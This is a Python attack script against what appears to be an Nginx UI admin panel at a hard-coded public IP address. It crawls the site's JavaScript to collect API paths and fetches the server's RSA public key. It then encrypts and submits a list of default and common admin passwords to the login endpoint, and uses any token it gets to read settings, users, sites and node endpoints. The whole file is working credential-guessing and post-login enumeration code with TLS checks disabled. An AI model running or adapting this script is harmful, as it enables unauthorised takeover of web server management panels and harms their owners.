import json, re, ssl, time, base64, hashlib, os, random, urllib.request, urllib.error

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
UA = {"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126 Safari/537.36"}
BASE = "http://38.145.218.130:9000"
S = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))

def req(url, method="GET", headers=None, body=None, timeout=25):
    h = dict(UA)
    if headers: h.update(headers)
    data = None
    if body is not None:
        if isinstance(body, (dict, list)):
            body = json.dumps(body); h.setdefault("Content-Type", "application/json")
        data = body.encode() if isinstance(body, str) else body
    r = urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        resp = S.open(r, timeout=timeout); return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()
    except Exception as e:
        return 0, {}, ("ERR:" + repr(e)).encode()

st, hd, b = req(BASE + "/")
html = b.decode("utf-8", "replace")
seeds = set(x[2:] for x in re.findall(r'\./([A-Za-z0-9_\-.]+\.js)', html))
seeds |= set(x[2:] for x in re.findall(r'\./(assets/[A-Za-z0-9_\-.]+\.js)', html))
alljs = {}
q = list(seeds)
seen = set()
while q and len(seen) < 400:
    n = q.pop(0)
    if n in seen: continue
    seen.add(n)
    u = BASE + "/assets/" + n if "/" not in n and not n.startswith("assets") else BASE + "/" + n.lstrip("./")
    st, hd, b = req(u)
    if st == 200 and len(b) > 100:
        t = b.decode("utf-8", "replace")
        alljs[n] = t
        for m in re.findall(r'\./(assets/[A-Za-z0-9_\-.]+\.js|\.?[A-Za-z0-9_\-.]+\.js)', t):
            m = m[2:] if m.startswith("./") else m
            if m not in seen: q.append(m)
    if len(alljs) % 20 == 0: time.sleep(0.05)
print("fetched js", len(alljs), "bytes", sum(len(v) for v in alljs.values()))

big = "\n".join(alljs.values())
# login chunk
for name, t in alljs.items():
    if "Login" in name or "login" in t[:2000]:
        idx = t.find("login")
        print("CHUNK", name, len(t))
        for m in list(re.finditer("login", t))[:6]:
            i = m.start()
            print("  L>", t[max(0, i-250):i+300].replace("\n", " ")[:520])

# api endpoint literals across all chunks
cand = set(re.findall(r'["\'`](/[A-Za-z0-9_\-./{}$:]{2,80})["\'`]', big))
api = sorted(c for c in cand if ("/" in c and len(c) < 60))
print("ALL PATH LITERALS:", len(api))
print(" | ".join(api[:600]))

def b64u(x): return base64.urlsafe_b64encode(x).rstrip(b"=")

def der_parse(data, i=0):
    tag = data[i]; i += 1
    l = data[i]; i += 1
    if l & 0x80:
        nb = l & 0x7f; l = int.from_bytes(data[i:i+nb], "big"); i += nb
    return tag, data[i:i+l], i+l

def parse_rsa_pubkey(pem):
    body = "".join(l for l in pem.strip().splitlines() if not l.startswith("-"))
    der = base64.b64decode(body)
    tag, seq, _ = der_parse(der, 0)
    t1, nb, i = der_parse(seq, 0)
    n = int.from_bytes(nb, "big")
    t2, eb, j = der_parse(seq, i)
    e = int.from_bytes(eb, "big")
    return n, e

def rsa_pkcs1v15(pem, msg_bytes):
    n, e = parse_rsa_pubkey(pem)
    k = (n.bit_length() + 7) // 8
    ps_len = k - 3 - len(msg_bytes)
    if ps_len < 8: raise ValueError("msg too long")
    ps = bytes(random.randint(1, 255) for _ in range(ps_len))
    em = b"\x00\x02" + ps + b"\x00" + msg_bytes
    c = pow(int.from_bytes(em, "big"), e, n)
    return base64.b64encode(c.to_bytes(k, "big")).decode()

def encrypt_payload(pem, obj):
    return {"encrypted_params": rsa_pkcs1v15(pem, json.dumps(obj).encode())}

# get public key
st, hd, b = req(BASE + "/api/crypto/public_key", "POST", body={"timestamp": int(time.time()), "fingerprint": "probe-fp-0101"})
print("pubkey status", st)
pk = json.loads(b).get("public_key")
print("pubkey head", pk[:60].replace("\n", " "))
n, e = parse_rsa_pubkey(pk)
print("n bits", n.bit_length(), "e", e)

# try login payloads
fields_variants = [("name","password"), ("username","password")]
creds = [("admin","admin"),("admin","admin123"),("admin","123456"),("admin","nginx-ui"),("admin","nginxui"),("admin","password"),("admin","admin888"),("admin","Admin@123"),("admin","changeme"),("admin","nginx"),("admin","admin@123"),("admin","admin123456"),("admin","NginxUI@123"),("admin","12345678"),("root","root"),("root","toor"),("nginx-ui","nginx-ui"),("nginxui","nginxui"),("admin","nginxui123"),("admin","nginx-ui.com"),("admin","NginxUI"),("admin","1234"),("admin","admin1"),("admin","secret"),("admin","qwerty")]
tok=None; userinfo=None
for fn, fpw in fields_variants:
    for u,p in creds:
        pl = {fn: u, fpw: p}
        body = json.dumps(encrypt_payload(pk, pl))
        st, hd, b = req(BASE + "/api/login", "POST", headers={"Content-Type":"application/json"}, body=body)
        t = b[:200].decode("utf-8", "replace").replace("\n"," ")
        print(f"login({fn}) {u}/{p} -> {st} {t}")
        if st == 200:
            try:
                j = json.loads(b)
                tok = j.get("token")
                userinfo = j
            except Exception: pass
            if tok or '"token"' in t or "token" in t:
                break
        time.sleep(0.25)
    if tok or (t and "incorrect" in t.lower()) or (t and "错误" in t):
        break

if tok:
    print("TOKEN", tok[:80])
    H = {"Authorization": tok}
    for p in ["/api/settings", "/api/nginx/status", "/api/sites", "/api/streams", "/api/users", "/api/upstreams", "/api/debug/requests", "/api/analytic", "/api/node", "/api/nodes"]:
        st, hd, b = req(BASE + p, headers=H)
        print(f"AUTH {p} -> {st} len={len(b)} :: {b[:400].decode('utf-8','replace').replace(chr(10),' ')}")
        time.sleep(0.2)
else:
    print("no token")
